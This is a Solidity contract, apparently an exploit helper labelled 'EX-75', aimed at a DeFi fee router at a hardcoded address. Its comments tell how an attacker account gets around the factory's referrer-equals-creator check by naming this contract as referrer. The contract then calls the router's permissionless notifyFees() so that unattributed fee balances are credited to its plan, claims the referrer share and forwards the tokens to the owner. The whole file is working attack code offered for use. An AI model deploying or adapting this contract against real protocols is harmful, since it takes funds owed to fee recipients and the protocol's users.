// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPeepsFeeRouterLike {
    function notifyFees(address launchToken, address token0, address token1, uint256 amount0, uint256 amount1) external;
    function claim(address asset) external returns (uint256);
}

/// @notice Referrer helper for EX-75. The factory rejects referrer == creator,
/// so the attacker EOA creates the token with referrer = this contract;
/// this contract then calls permissionless notifyFees() and pulls its 1/6 share.
contract PeepsClaimer {
    address public immutable owner;
    IPeepsFeeRouterLike public constant FEE_ROUTER =
        IPeepsFeeRouterLike(0xd72999F9feC33cDC16BcA790ED5C66026Dc81B1D);

    error NotOwner();
    error ZeroAddress();
    error ZeroClaim();
    error ClaimBelowMin();
    error TransferFailed();

    constructor(address owner_) {
        if (owner_ == address(0)) revert ZeroAddress();
        owner = owner_;
    }

    modifier onlyOwner() {
        if (msg.sender != owner) revert NotOwner();
        _;
    }

    /// @notice Attribute free fee-router balance to launchToken's plan, then
    /// claim this contract's referrer share and forward the token to owner.
    function notifyAndClaim(address launchToken, address asset, uint256 amountCap, uint256 minClaim)
        external
        onlyOwner
        returns (uint256 claimed)
    {
        FEE_ROUTER.notifyFees(launchToken, asset, asset, amountCap, 0);
        claimed = FEE_ROUTER.claim(asset);
        if (claimed == 0) revert ZeroClaim();
        if (claimed < minClaim) revert ClaimBelowMin();
        uint256 bal = IERC20Like(asset).balanceOf(address(this));
        if (bal < claimed) revert TransferFailed();
        if (!IERC20Like(asset).transfer(owner, bal)) revert TransferFailed();
    }

    function sweep(address token) external onlyOwner {
        uint256 bal = IERC20Like(token).balanceOf(address(this));
        if (bal > 0 && !IERC20Like(token).transfer(owner, bal)) revert TransferFailed();
    }
}
